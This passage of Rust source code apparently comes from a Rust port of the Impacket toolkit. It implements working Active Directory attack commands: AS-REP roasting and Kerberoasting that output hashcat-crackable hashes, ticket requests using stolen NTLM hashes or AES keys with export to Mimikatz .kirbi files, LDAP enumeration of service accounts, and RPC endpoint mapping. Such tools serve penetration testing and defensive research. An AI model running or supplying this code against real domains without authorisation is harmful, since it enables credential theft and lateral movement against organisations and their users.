                    spec.username, spec.domain, error_code.name(), error_code.0
                );
            }
            Ok((rep, _)) => {
                if let Some(hc) = rep.to_hashcat_format() {
                    println!("{}", hc);
                } else {
                    println!("[*] AS-REP received but no roastable cipher extracted.");
                }
            }
            Err(e) => {
                eprintln!("[-] GetNPUsers FAST error: {}", e);
                std::process::exit(1);
            }
        }
        return;
    }

    let resp = if let Some(proxy_addr) = &kdc_proxy {
        let (phost, pport) = if let Some((h, p)) = proxy_addr.rsplit_once(':') {
            (h, p.parse().unwrap_or(DEFAULT_KKDCP_PORT))
        } else {
            (proxy_addr.as_str(), DEFAULT_KKDCP_PORT)
        };
        let req = Krb5AsReq::new(&spec.domain, &spec.username, spec.compat_profile);
        println!("[*] Tunneling GetNPUsers AS-REQ through MS-KKDCP proxy at {}:{} ({})", phost, pport, DEFAULT_KKDCP_PATH);
        send_as_req_kkdcp_live(phost, pport, DEFAULT_KKDCP_PATH, &req, DEFAULT_TIMEOUT)
    } else {
        get_np_users_live(
            kdc_host,
            88,
            &spec.domain,
            &spec.username,
            spec.compat_profile,
            DEFAULT_TIMEOUT,
        )
    };

    match resp {
        Ok(KdcAsResponse::Error { error_code, .. }) => {
            println!(
                "[-] User '{}@{}': {} (code={})",
                spec.username, spec.domain, error_code.name(), error_code.0
            );
        }
        Ok(rep) => {
            if let Some(hc) = rep.to_hashcat_format() {
                println!("{}", hc);
            } else {
                println!("[*] AS-REP received but no roastable cipher extracted.");
            }
        }
        Err(e) => {
            eprintln!("[-] GetNPUsers error: {}", e);
            std::process::exit(1);
        }
    }
}

fn cmd_get_tgt(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() {
        println!("Usage: getTGT <DOMAIN/USER[:PASSWORD]@KDC_IP> [options]");
        println!("Options:");
        println!("  -hashes LM:NT        NTLM hash authentication (:NT)");
        println!("  -aesKey <HEX>        Kerberos AES key (128 or 256 bits)");
        println!("  -cert <FILE>         X.509 certificate file (PEM/DER) for PKINIT");
        println!("  -key <FILE>          RSA private key file (PEM/DER) for PKINIT");
        println!("  -pfx <FILE>          PKCS#12 certificate container (.pfx/.p12) for PKINIT");
        println!("  -pfx-pass <PASS>     Password for PKCS#12 container");
        println!("  -out <FILE>          Output ccache file (default: <USER>.ccache)");
        println!("  -kirbi <FILE>        Output Windows Mimikatz .kirbi file");
        println!("  -save                Save TGT to default ccache file");
        println!("  -fast <FILE>         FAST armor ticket file (.ccache or .kirbi, RFC 6113)");
        println!("  -kdc-proxy <HOST[:PORT]> Tunnel AS-REQ via MS-KKDCP over HTTPS (port 443)");
        println!("  -dc-ip <IP>          Domain Controller IP (overrides target)");
        println!("  -port <PORT>         KDC port (default 88)");
        return;
    }
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };

    let mut aes_key_hex: Option<String> = None;
    let mut cert_file: Option<String> = None;
    let mut key_file: Option<String> = None;
    let mut pfx_file: Option<String> = None;
    let mut pfx_pass: Option<String> = None;
    let mut out_file: Option<String> = None;
    let mut kirbi_file: Option<String> = None;
    let mut fast_file: Option<String> = None;
    let mut kdc_proxy: Option<String> = None;
    let mut dc_ip: Option<String> = None;
    let mut port: u16 = 88;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-aesKey" if i + 1 < args.len() => {
                aes_key_hex = Some(args[i + 1].clone());
                i += 2;
            }
            "-cert" if i + 1 < args.len() => {
                cert_file = Some(args[i + 1].clone());
                i += 2;
            }
            "-key" if i + 1 < args.len() => {
                key_file = Some(args[i + 1].clone());
                i += 2;
            }
            "-pfx" if i + 1 < args.len() => {
                pfx_file = Some(args[i + 1].clone());
                i += 2;
            }
            "-pfx-pass" if i + 1 < args.len() => {
                pfx_pass = Some(args[i + 1].clone());
                i += 2;
            }
            "-out" | "-outputfile" if i + 1 < args.len() => {
                out_file = Some(args[i + 1].clone());
                i += 2;
            }
            "-kirbi" if i + 1 < args.len() => {
                kirbi_file = Some(args[i + 1].clone());
                i += 2;
            }
            "-save" => {
                i += 1;
            }
            "-fast" if i + 1 < args.len() => {
                fast_file = Some(args[i + 1].clone());
                i += 2;
            }
            "-kdc-proxy" | "-kkdcp" if i + 1 < args.len() => {
                kdc_proxy = Some(args[i + 1].clone());
                i += 2;
            }
            "-dc-ip" if i + 1 < args.len() => {
                dc_ip = Some(args[i + 1].clone());
                i += 2;
            }
            "-port" if i + 1 < args.len() => {
                port = args[i + 1].parse().unwrap_or(88);
                i += 2;
            }
            _ => {
                i += 1;
            }
        }
    }

    let kdc_host = dc_ip.as_deref().unwrap_or_else(|| spec.effective_target_ip());
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0);

    let mut pkinit_dh_state: Option<PkinitDhState> = None;

    let req_result = (|| -> Result<Krb5AsReq, CoreError> {
        if let Some(ppath) = &pfx_file {
            let pfx_bytes = std::fs::read(ppath).map_err(|e| {
                CoreError::ProtocolError(format!("Failed reading PKCS#12 file '{}': {}", ppath, e))
            })?;
            let pass = pfx_pass.as_deref().unwrap_or("");
            let cred = PkinitCredentials::from_pfx(&pfx_bytes, pass)?;
            let nanos = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_nanos())
                .unwrap_or(0);
            let mut seed_mat = Vec::new();
            seed_mat.extend_from_slice(&nanos.to_le_bytes());
            seed_mat.extend_from_slice(spec.username.as_bytes());
            seed_mat.extend_from_slice(spec.domain.as_bytes());
            let seed = impacket_crypto::sha256(&seed_mat);
            let dh = PkinitDhState::new_group14(&seed)?;
            let req = Krb5AsReq::with_pkinit_preauth(&spec.domain, &spec.username, &cred, &dh, now)?;
            pkinit_dh_state = Some(dh);
            Ok(req)
        } else if let Some(cpath) = &cert_file {
            let cert_bytes = std::fs::read(cpath).map_err(|e| {
                CoreError::ProtocolError(format!("Failed reading certificate '{}': {}", cpath, e))
            })?;
            let key_bytes = if let Some(kpath) = &key_file {
                std::fs::read(kpath).map_err(|e| {
                    CoreError::ProtocolError(format!("Failed reading private key '{}': {}", kpath, e))
                })?
            } else {
                cert_bytes.clone()
            };
            let cred = PkinitCredentials::from_pem_or_der(&cert_bytes, &key_bytes)?;
            let nanos = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_nanos())
                .unwrap_or(0);
            let mut seed_mat = Vec::new();
            seed_mat.extend_from_slice(&nanos.to_le_bytes());
            seed_mat.extend_from_slice(spec.username.as_bytes());
            seed_mat.extend_from_slice(spec.domain.as_bytes());
            let seed = impacket_crypto::sha256(&seed_mat);
            let dh = PkinitDhState::new_group14(&seed)?;
            let req = Krb5AsReq::with_pkinit_preauth(&spec.domain, &spec.username, &cred, &dh, now)?;
            pkinit_dh_state = Some(dh);
            Ok(req)
        } else if let Some(hex_str) = &aes_key_hex {
            let bytes = impacket_core::decode_hex(hex_str).map_err(|e| {
                CoreError::ProtocolError(format!("Invalid AES key hex: {}", e))
            })?;
            if bytes.len() == 32 {
                let mut k = [0u8; 32];
                k.copy_from_slice(&bytes);
                Krb5AsReq::with_aes256_preauth(&spec.domain, &spec.username, &k, now)
            } else if bytes.len() == 16 {
                let mut k = [0u8; 16];
                k.copy_from_slice(&bytes);
                Krb5AsReq::with_aes128_preauth(&spec.domain, &spec.username, &k, now)
            } else {
                Err(CoreError::ProtocolError("AES key must be 16 or 32 bytes".into()))
            }
        } else if let Some(h) = &spec.hashes {
            Ok(Krb5AsReq::with_rc4_preauth(&spec.domain, &spec.username, &h.nt, now))
        } else if let Some(p) = &spec.password {
            let salt = format!("{}{}", spec.domain.to_uppercase(), spec.username);
            let aes_key = string_to_key_aes256(p.expose_secret(), &salt, 4096);
            Krb5AsReq::with_aes256_preauth(&spec.domain, &spec.username, &aes_key, now)
        } else {
            Err(CoreError::ProtocolError("getTGT needs a password, -hashes :NT, -aesKey <HEX>, -cert/-key, or -pfx (PKINIT)".into()))
        }
    })();

    let req = match req_result {
        Ok(r) => r,
        Err(e) => {
            eprintln!("[-] getTGT error: {}", e);
            std::process::exit(1);
        }
    };

    let as_rep_resp = if let Some(ffile) = &fast_file {
        let fbytes = match std::fs::read(ffile) {
            Ok(b) => b,
            Err(e) => {
                eprintln!("[-] Failed reading FAST armor file '{}': {}", ffile, e);
                std::process::exit(1);
            }
        };
        let armor_config = match CCache::parse(&fbytes) {
            Ok(cc) => FastArmorConfig::from_ccache(&cc),
            Err(_) => FastArmorConfig::from_kirbi_bytes(&fbytes),
        };
        let armor_config = match armor_config {
            Ok(c) => c,
            Err(e) => {
                eprintln!("[-] Failed loading FAST armor credential: {}", e);
                std::process::exit(1);
            }
        };
        println!(
            "[*] Armoring AS-REQ with FAST (RFC 6113, armor principal: {}@{}, etype: {})",
            armor_config.armor_client_name, armor_config.armor_realm, armor_config.armor_etype
        );
        match send_fast_armored_as_req_live(kdc_host, port, &armor_config, &req, None, DEFAULT_TIMEOUT) {
            Ok((as_resp, maybe_fast_rep)) => {
                if let Some(fast_rep) = maybe_fast_rep {
                    println!(
                        "[*] Decrypted inner EncKrbFastRep (nonce: {:#x}, padata count: {})",
                        fast_rep.nonce,
                        fast_rep.padata.len()
                    );
                }
                as_resp
            }
            Err(e) => {
                eprintln!("[-] getTGT FAST error: {}", e);
                std::process::exit(1);
            }
        }
    } else if let Some(proxy_addr) = &kdc_proxy {
        let (phost, pport) = if let Some((h, p)) = proxy_addr.rsplit_once(':') {
            (h, p.parse().unwrap_or(DEFAULT_KKDCP_PORT))
        } else {
            (proxy_addr.as_str(), DEFAULT_KKDCP_PORT)
        };
        println!("[*] Tunneling AS-REQ through MS-KKDCP proxy at {}:{} ({})", phost, pport, DEFAULT_KKDCP_PATH);
        match send_as_req_kkdcp_live(phost, pport, DEFAULT_KKDCP_PATH, &req, DEFAULT_TIMEOUT) {
            Ok(r) => r,
            Err(e) => {
                eprintln!("[-] getTGT KKDCP proxy error: {}", e);
                std::process::exit(1);
            }
        }
    } else {
        match send_as_req_live(kdc_host, port, &req, DEFAULT_TIMEOUT) {
            Ok(r) => r,
            Err(e) => {
                eprintln!("[-] getTGT error: {}", e);
                std::process::exit(1);
            }
        }
    };

    match as_rep_resp {
        KdcAsResponse::AsRep { realm, username, ticket, enc_part_etype, enc_part_cipher, padata } => {
            println!(
                "[+] TGT obtained for {}@{} (AS-REP enc-part etype {})",
                username, realm, enc_part_etype
            );

            let resp_obj = KdcAsResponse::AsRep {
                realm: realm.clone(),
                username: username.clone(),
                ticket: ticket.clone(),
                enc_part_etype,
                enc_part_cipher: enc_part_cipher.clone(),
                padata: padata.clone(),
            };

            let tgt_res: Result<TgtSession, CoreError> = (|| -> Result<TgtSession, CoreError> {
                if let Some(dh) = &pkinit_dh_state {
                    let pk_rep = padata.iter().find(|(t, _)| *t == 17);
                    if let Some((_, rep_data)) = pk_rep {
                        let reply_key = derive_pkinit_reply_key(rep_data, dh, enc_part_etype)?;
                        println!("[*] Derived PKINIT reply key ({} bytes) via Oakley Group 14 DH", reply_key.len());
                        if enc_part_etype == 18 {
                            let mut k = [0u8; 32];
                            k.copy_from_slice(&reply_key[..32]);
                            resp_obj.decrypt_tgt_session_aes256(&k)
                        } else if enc_part_etype == 17 {
                            let mut k = [0u8; 16];
                            k.copy_from_slice(&reply_key[..16]);
                            resp_obj.decrypt_tgt_session_aes128(&k)
                        } else if enc_part_etype == 23 {
                            let mut k = [0u8; 16];
                            k.copy_from_slice(&reply_key[..16]);
                            resp_obj.decrypt_tgt_session(&k)
                        } else {
                            Err(CoreError::ProtocolError(format!("Unsupported AS-REP enc-part etype: {}", enc_part_etype)))
                        }
                    } else {
                        Err(CoreError::ProtocolError("KDC did not return PA-PK-AS-REP in response".into()))
                    }
                } else if let Some(hex_str) = &aes_key_hex {
                    let bytes = impacket_core::decode_hex(hex_str).map_err(|e| {
                        CoreError::ProtocolError(format!("Invalid AES key hex: {}", e))
                    })?;
                    if bytes.len() == 32 {
                        let mut k = [0u8; 32];
                        k.copy_from_slice(&bytes);
                        resp_obj.decrypt_tgt_session_aes256(&k)
                    } else if bytes.len() == 16 {
                        let mut k = [0u8; 16];
                        k.copy_from_slice(&bytes);
                        resp_obj.decrypt_tgt_session_aes128(&k)
                    } else {
                        Err(CoreError::ProtocolError("Invalid AES key length".into()))
                    }
                } else if let Some(h) = &spec.hashes {
                    resp_obj.decrypt_tgt_session(&h.nt)
                } else if let Some(p) = &spec.password {
                    let salt = format!("{}{}", spec.domain.to_uppercase(), spec.username);
                    let aes_key = string_to_key_aes256(p.expose_secret(), &salt, 4096);
                    resp_obj.decrypt_tgt_session_aes256(&aes_key)
                } else {
                    Err(CoreError::ProtocolError("No key material available to decrypt AS-REP".into()))
                }
            })();

            match tgt_res {
                Ok(tgt) => {
                    let ccache = tgt.to_ccache();
                    println!(
                        "[*] TGT Session Key: {} (etype {})",
                        impacket_core::encode_hex(&tgt.session_key_bytes),
                        tgt.session_key_etype
                    );

                    let default_path = format!("{}.ccache", spec.username);
                    let final_ccache_path = out_file.as_deref().unwrap_or(&default_path);

                    if let Err(e) = std::fs::write(final_ccache_path, ccache.to_bytes()) {
                        eprintln!("[-] Failed writing ccache to '{}': {}", final_ccache_path, e);
                    } else {
                        println!("[+] Saved TGT to CCache file '{}'", final_ccache_path);
                    }

                    if let Some(kpath) = &kirbi_file {
                        match ccache.to_kirbi() {
                            Ok(kbytes) => {
                                if let Err(e) = std::fs::write(kpath, kbytes) {
                                    eprintln!("[-] Failed writing kirbi to '{}': {}", kpath, e);
                                } else {
                                    println!("[+] Saved TGT to Kirbi file '{}'", kpath);
                                }
                            }
                            Err(e) => eprintln!("[-] Failed generating kirbi ticket: {}", e),
                        }
                    }
                }
                Err(e) => {
                    println!("[*] Raw AS-REP received, but decryption skipped or failed: {}", e);
                }
            }
        }
        KdcAsResponse::Error { error_code, .. } => {
            println!("[-] {}@{}: {}", spec.username, spec.domain, error_code.name());
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct GetUserSpnsOptions {
    pub do_request: bool,
    pub do_save: bool,
    pub target_spn: Option<String>,
    pub target_user: Option<String>,
    pub output_file: Option<String>,
    pub dc_ip: Option<String>,
    pub port: u16,
    pub requested_etypes: Vec<KerberosEType>,
}

pub fn parse_get_user_spns_options(args: &[String]) -> Result<GetUserSpnsOptions, String> {
    let mut do_request = false;
    let mut do_save = false;
    let mut target_spn = None;
    let mut target_user = None;
    let mut output_file = None;
    let mut dc_ip = None;
    let mut port: u16 = 389;
    let mut requested_etypes = vec![KerberosEType::Rc4Hmac];
    let mut explicit_etype = false;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-request" => {
                do_request = true;
                i += 1;
            }
            "-save" => {
                do_save = true;
                i += 1;
            }
            "-spn" if i + 1 < args.len() => {
                target_spn = Some(args[i + 1].clone());
                i += 2;
            }
            "-request-user" | "-user" if i + 1 < args.len() => {
                target_user = Some(args[i + 1].clone());
                i += 2;
            }
            "-outputfile" | "-output-file" | "-o" if i + 1 < args.len() => {
                output_file = Some(args[i + 1].clone());
                i += 2;
            }
            "-aes" => {
                if !explicit_etype {
                    requested_etypes = vec![
                        KerberosEType::Aes256CtsHmacSha1_96,
                        KerberosEType::Aes128CtsHmacSha1_96,
                    ];
                }
                i += 1;
            }
            "-etype" if i + 1 < args.len() => {
                explicit_etype = true;
                match args[i + 1].to_lowercase().as_str() {
                    "rc4" | "23" => requested_etypes = vec![KerberosEType::Rc4Hmac],
                    "aes128" | "17" => requested_etypes = vec![KerberosEType::Aes128CtsHmacSha1_96],
                    "aes256" | "18" => requested_etypes = vec![KerberosEType::Aes256CtsHmacSha1_96],
                    "aes128-sha2" | "aes128-sha256" | "19" => {
                        requested_etypes = vec![KerberosEType::Aes128CtsHmacSha256_128];
                    }
                    "aes256-sha2" | "aes256-sha384" | "20" => {
                        requested_etypes = vec![KerberosEType::Aes256CtsHmacSha384_192];
                    }
                    "aes-sha2" => {
                        requested_etypes = vec![
                            KerberosEType::Aes256CtsHmacSha384_192,
                            KerberosEType::Aes128CtsHmacSha256_128,
                        ];
                    }
                    "aes" => {
                        requested_etypes = vec![
                            KerberosEType::Aes256CtsHmacSha1_96,
                            KerberosEType::Aes128CtsHmacSha1_96,
                        ];
                    }
                    "all" => {
                        requested_etypes = vec![
                            KerberosEType::Rc4Hmac,
                            KerberosEType::Aes256CtsHmacSha1_96,
                            KerberosEType::Aes128CtsHmacSha1_96,
                            KerberosEType::Aes256CtsHmacSha384_192,
                            KerberosEType::Aes128CtsHmacSha256_128,
                        ];
                    }
                    other => {
                        return Err(format!(
                            "Unknown Kerberos etype '{}' (expected: rc4, aes128, aes256, aes128-sha2, aes256-sha2, aes-sha2, aes, all)",
                            other
                        ));
                    }
                }
                i += 2;
            }
            "-dc-ip" if i + 1 < args.len() => {
                dc_ip = Some(args[i + 1].clone());
                i += 2;
            }
            "-port" if i + 1 < args.len() => {
                if let Ok(p) = args[i + 1].parse() {
                    port = p;
                }
                i += 2;
            }
            _ => i += 1,
        }
    }

    Ok(GetUserSpnsOptions {
        do_request,
        do_save,
        target_spn,
        target_user,
        output_file,
        dc_ip,
        port,
        requested_etypes,
    })
}

fn cmd_get_user_spns(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        eprintln!("Usage: impacket-rs GetUserSPNs <TARGET> [-request] [-aes] [-etype <rc4|aes128|aes256|all>] [-user <name>] [-spn <spn>] [-outputfile <file>] [-save] [-dc-ip <ip>] [-port <port>]");
        eprintln!("       impacket-rs GetUserSPNs domain/user:password@target-ip -request -outputfile hashes.txt");
        if args.iter().any(|a| a == "-h" || a == "--help") {
            return;
        }
        std::process::exit(1);
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Error parsing target: {}", e);
            std::process::exit(1);
        }
    };

    let opts = match parse_get_user_spns_options(args) {
        Ok(o) => o,
        Err(e) => {
            eprintln!("[-] Error parsing GetUserSPNs options: {}", e);
            std::process::exit(1);
        }
    };

    let kdc_host = opts.dc_ip.as_deref().unwrap_or_else(|| spec.effective_target_ip());
    let addr = format!("{}:{}", kdc_host, opts.port);

    println!("[*] Connecting to LDAP server at {}...", addr);
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] Failed to connect to LDAP server at {}: {}", addr, e);
            std::process::exit(1);
        }
    };

    let bind_dn = if spec.username.is_empty() {
        String::new()
    } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };

    let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        println!("[*] Performing LDAP bind as '{}'...", bind_dn);
        if let Err(e) = client.bind_simple(&bind_dn, password) {
            eprintln!("[-] LDAP bind failed: {}", e);
            std::process::exit(1);
        }
    } else {
        println!("[*] Performing anonymous LDAP bind...");
        if let Err(e) = client.bind_simple("", "") {
            eprintln!("[-] Anonymous LDAP bind failed: {}", e);
            std::process::exit(1);
        }
    }

    let base_dn = domain_to_base_dn(&spec.domain);
    let filter = filter_and(&[
        filter_equality("objectCategory", "person"),
        filter_present("servicePrincipalName"),
    ]);

    let attributes = [
        "servicePrincipalName",
        "sAMAccountName",
        "pwdLastSet",
        "userAccountControl",
    ];

    println!("[*] Searching for SPN accounts in '{}'...", base_dn);
    let entries = match client.search(&base_dn, SearchScope::WholeSubtree, &filter, &attributes) {
        Ok(e) => e,
        Err(e) => {
            eprintln!("[-] LDAP search failed: {}", e);
            std::process::exit(1);
        }
    };

    struct SpnAccount {
        sam_name: String,
        spns: Vec<String>,
        pwd_last_set: String,
        uac: u32,
    }

    let mut accounts = Vec::new();
    for entry in &entries {
        let mut sam = String::new();
        let mut spns = Vec::new();
        let mut pwd_last_set = String::from("N/A");
        let mut uac = 0u32;

        for (attr, vals) in &entry.attributes {
            if attr.eq_ignore_ascii_case("sAMAccountName") {
                if let Some(v) = vals.first() {
                    sam = String::from_utf8_lossy(v).to_string();
                }
            } else if attr.eq_ignore_ascii_case("servicePrincipalName") {
                for v in vals {
                    spns.push(String::from_utf8_lossy(v).to_string());
                }
            } else if attr.eq_ignore_ascii_case("userAccountControl") {
                if let Some(v) = vals.first() {
                    if let Ok(s) = std::str::from_utf8(v) {
                        uac = s.parse().unwrap_or(0);
                    }
                }
            } else if attr.eq_ignore_ascii_case("pwdLastSet") {
                if let Some(v) = vals.first() {
                    if let Ok(s) = std::str::from_utf8(v) {
                        pwd_last_set = format_filetime_str(s);
                    }
                }
            }
        }

        if (uac & 0x0002) == 0 && !sam.is_empty() && !spns.is_empty() {
            if let Some(ref filter_user) = opts.target_user {
                if !sam.eq_ignore_ascii_case(filter_user) {
                    continue;
                }
            }
            accounts.push(SpnAccount {
                sam_name: sam,
                spns,
                pwd_last_set,
                uac,
            });
        }
    }

    println!("[+] Discovered {} account(s) with SPNs:", accounts.len());
    println!("{:<32} {:<20} {:<24} {:<10}", "ServicePrincipalName", "Name", "PwdLastSet", "UAC");
    println!("{}", "-".repeat(90));
    for acc in &accounts {
        for spn in &acc.spns {
            println!("{:<32} {:<20} {:<24} 0x{:08X}", spn, acc.sam_name, acc.pwd_last_set, acc.uac);
        }
    }
    println!();

    if !opts.do_request {
        return;
    }

    println!("[*] Requesting TGT for Kerberos authentication...");
    let nt_hash: [u8; 16] = if let Some(h) = &spec.hashes {
        h.nt
    } else if let Some(p) = &spec.password {
        compute_ntlm_hashes(p.expose_secret()).nt
    } else {
        eprintln!("[-] -request requires password or -hashes :NT");
        std::process::exit(1);
    };

    let tgt_response = match get_tgt_live(kdc_host, 88, &spec.domain, &spec.username, &nt_hash, DEFAULT_TIMEOUT) {
        Ok(KdcAsResponse::AsRep { realm, username, ticket, enc_part_cipher, .. }) => {
            println!("[+] TGT obtained for {}@{}", username, realm);
            (ticket, enc_part_cipher)
        }
        Ok(KdcAsResponse::Error { error_code, .. }) => {
            eprintln!("[-] KDC error requesting TGT: {}", error_code.name());
            std::process::exit(1);
        }
        Err(e) => {
            eprintln!("[-] Failed getting TGT: {}", e);
            std::process::exit(1);
        }
    };

    let (tgt_ticket, enc_part_cipher) = tgt_response;
    let (session_key_etype, session_key) = match extract_session_key_from_as_rep(&enc_part_cipher, &nt_hash) {
        Ok(k) => k,
        Err(e) => {
            eprintln!("[-] Failed extracting session key from AS-REP: {}", e);
            std::process::exit(1);
        }
    };

    println!("[*] Decrypted TGT session key (etype {})", session_key_etype);

    let now_unix = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0);

    for acc in &accounts {
        for spn in &acc.spns {
            if let Some(ref filter_spn) = opts.target_spn {
                if !spn.eq_ignore_ascii_case(filter_spn) {
                    continue;
                }
            }

            println!("[*] Requesting TGS for SPN '{}' ({})", spn, acc.sam_name);
            let tgs_req = Krb5TgsReq::new(
                &spec.domain,
                &spec.username,
                spn,
                &tgt_ticket,
                &session_key,
                session_key_etype,
                &opts.requested_etypes,
            );

            match get_tgs_live(kdc_host, 88, &tgs_req, now_unix, DEFAULT_TIMEOUT) {
                Ok(tgs_rep) => {
                    match tgs_rep.to_hashcat_format(&acc.sam_name, spn) {
                        Some(hashcat_line) => {
                            println!("{}", hashcat_line);
                            if let Some(ref out_file) = opts.output_file {
                                use std::io::Write;
                                match std::fs::OpenOptions::new()
                                    .create(true)
                                    .append(true)
                                    .open(out_file)
                                {
                                    Ok(mut f) => {
                                        if let Err(e) = writeln!(f, "{}", hashcat_line) {
                                            eprintln!("[-] Error writing to '{}': {}", out_file, e);
                                        } else {
                                            println!("[+] Appended hashcat ticket to '{}'", out_file);
                                        }
                                    }
                                    Err(e) => {
                                        eprintln!("[-] Failed opening output file '{}': {}", out_file, e);
                                    }
                                }
                            }
                        }
                        None => {
                            eprintln!(
                                "[-] Unable to format Hashcat string for ticket etype {}",
                                tgs_rep.ticket_enc_etype
                            );
                        }
                    }

                    if opts.do_save {
                        let ccache = tgs_rep.to_ccache(
                            &spec.domain,
                            &spec.username,
                            &session_key,
                            session_key_etype as u16,
                        );
                        let file_name = format!("{}.ccache", acc.sam_name);
                        match std::fs::write(&file_name, ccache.to_bytes()) {
                            Ok(()) => println!("[+] Saved ticket to '{}'", file_name),
                            Err(e) => eprintln!("[-] Failed to save ccache: {}", e),
                        }
                    }
                }
                Err(e) => {
                    eprintln!("[-] Failed getting TGS for {}: {}", spn, e);
                }
            }
        }
    }
}

fn print_rpcdump_entries(entries: &[EpmEndpointEntry]) {
    print!("{}", version::BANNER);
    println!("=== rpcdump Endpoint Mapper Report ({} endpoints) ===", entries.len());
    for entry in entries {
        let (proto_name, provider) = match lookup_known_interface(&entry.interface_uuid) {
            Some(info) => (info.description, info.provider_binary),
            None => ("Unmapped MSRPC Interface", "N/A"),
        };
        println!("Protocol : {}", proto_name);
        println!("Provider : {}", provider);
        println!(
            "UUID     : {} v{}.{} ({})",
            entry.interface_uuid, entry.version_major, entry.version_minor, entry.annotation
        );
        println!("Binding  : {}\n", entry.string_binding);
    }
}

fn print_rpcdump_entries_json(entries: &[EpmEndpointEntry]) {
    let mut records = Vec::new();
    for entry in entries {
        let (proto_name, provider) = match lookup_known_interface(&entry.interface_uuid) {
            Some(info) => (info.description, info.provider_binary),
            None => ("Unmapped MSRPC Interface", "N/A"),
        };
        records.push(format!(
            "{{\"protocol\":\"{}\",\"provider\":\"{}\",\"uuid\":\"{}\",\"version_major\":{},\"version_minor\":{},\"annotation\":\"{}\",\"binding\":\"{}\"}}",
            proto_name.replace('\\', "\\\\").replace('"', "\\\""),
            provider.replace('\\', "\\\\").replace('"', "\\\""),
            entry.interface_uuid,
            entry.version_major,
            entry.version_minor,
            entry.annotation.replace('\\', "\\\\").replace('"', "\\\""),
            entry.string_binding.replace('\\', "\\\\").replace('"', "\\\"")
        ));
    }
    println!("[{}]", records.join(","));
}

fn cmd_rpcdump(args: &[String]) {
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let mut port = 135u16;
    let mut format_json = false;
    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-port" if i + 1 < args.len() => {
                port = args[i + 1].parse().unwrap_or(135);
                i += 2;
            }
            "-json" | "--json" => {
                format_json = true;
                i += 1;
            }
            "-format" if i + 1 < args.len() => {
                if args[i + 1].to_lowercase() == "json" {
                    format_json = true;
                }
                i += 2;
            }
            _ => i += 1,
        }
    }
    match rpcdump_live(spec.effective_target_ip(), port, DEFAULT_TIMEOUT) {
        Ok(entries) => {
            if format_json {
                print_rpcdump_entries_json(&entries);
            } else {
                print_rpcdump_entries(&entries);
            }
        }
        Err(e) => {
            eprintln!("[-] rpcdump error: {}", e);
            std::process::exit(1);
        }
    }
}

fn cmd_rpcmap(args: &[String]) {
    print!("{}", version::BANNER);
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] usage: rpcmap <TARGET> [-port 135] [-pipe <PIPE>] [-brute-opnums] [-max-opnum 32]");
            eprintln!("[-] error: {}", e);
            std::process::exit(1);
        }
    };

    let mut port = 135u16;
    let mut pipe: Option<String> = None;
    let mut brute_opnums = false;
    let mut max_opnum = 32u16;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-port" => {
                if i + 1 < args.len() {
                    port = args[i + 1].parse().unwrap_or(135);
                    i += 1;
                }
            }
            "-pipe" => {
                if i + 1 < args.len() {
                    pipe = Some(args[i + 1].clone());
                    i += 1;
                }
            }
            "-brute-opnums" => {
                brute_opnums = true;
            }
            "-max-opnum"
                if i + 1 < args.len() => {
                    max_opnum = args[i + 1].parse().unwrap_or(32);
                    i += 1;
                }
            _ => {}
        }
        i += 1;
    }

    let host = spec.effective_target_ip();
    println!("[*] Connecting to {}...", host);

    struct ActiveIface {
        uuid: RpcUuid,
        vers_major: u16,
        vers_minor: u16,
        annotation: String,
        description: String,
    }

    let mut discovered: Vec<ActiveIface> = Vec::new();

    if let Some(pipe_name) = pipe {
        let cred = credential_from(&spec).unwrap_or(SmbCredential::Password(String::new()));
        let clean_pipe = pipe_name
            .trim_start_matches(r"\PIPE\")
            .trim_start_matches(r"\pipe\")
            .trim_start_matches('\\');
        println!("[*] Scanning SMB named pipe \\PIPE\\{}...", clean_pipe);

        // Phase 1: Try DCE/RPC Management Interface
        println!("[*] Probing DCE/RPC Remote Management Interface (MGMT)...");
        let mgmt_res = SmbPipeTransport::connect(
            host,
            &spec.domain,
            &spec.username,
            &cred,
            clean_pipe,
            MGMT_INTERFACE_UUID,
            MGMT_VERSION_MAJOR,
            MGMT_VERSION_MINOR,
            spec.compat_profile,
            DEFAULT_TIMEOUT,
        );

        let mut mgmt_success = false;
        if let Ok(transport) = mgmt_res {
            let mut mgmt = MgmtClient::new(transport);
            match mgmt.inq_if_ids() {
                Ok(if_ids) if !if_ids.is_empty() => {
                    println!("[+] MGMT inq_if_ids returned {} registered interface(s):", if_ids.len());
                    mgmt_success = true;
                    for if_id in if_ids {
                        let known = lookup_known_interface(&if_id.uuid);
                        let desc = known.map(|k| k.description).unwrap_or("Unmapped Interface");
                        let annot = known.map(|k| k.short_name).unwrap_or("Custom/Dynamic");
                        discovered.push(ActiveIface {
                            uuid: if_id.uuid,
                            vers_major: if_id.vers_major,
                            vers_minor: if_id.vers_minor,
